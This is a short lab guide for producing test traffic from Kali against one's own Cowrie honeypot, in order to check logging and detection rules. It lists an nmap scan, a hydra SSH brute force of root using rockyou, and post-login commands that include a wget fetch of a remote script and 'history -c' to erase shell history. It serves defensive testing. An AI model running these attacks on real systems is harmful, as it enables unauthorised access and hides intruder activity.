# Generating test traffic from Kali (lab only)

Run these **only against your own honeypot** to verify logging and rules fire.

```bash
# Port scan
nmap -sV -p 2222,2223 <honeypot-ip>

# Brute force (should trigger HP-001)
hydra -l root -P /usr/share/wordlists/rockyou.txt.gz -s 2222 ssh://<honeypot-ip> -t 4   # unzip rockyou first, or use a small list

# Interactive session: login, then run commands to trigger HP-002..HP-008
ssh root@<honeypot-ip> -p 2222
  uname -a
  wget http://example.com/x.sh
  crontab -l
  history -c
```

Then confirm: `tail data/logs/cowrie.json` and `python scripts/analyze.py data/logs/cowrie.json`.
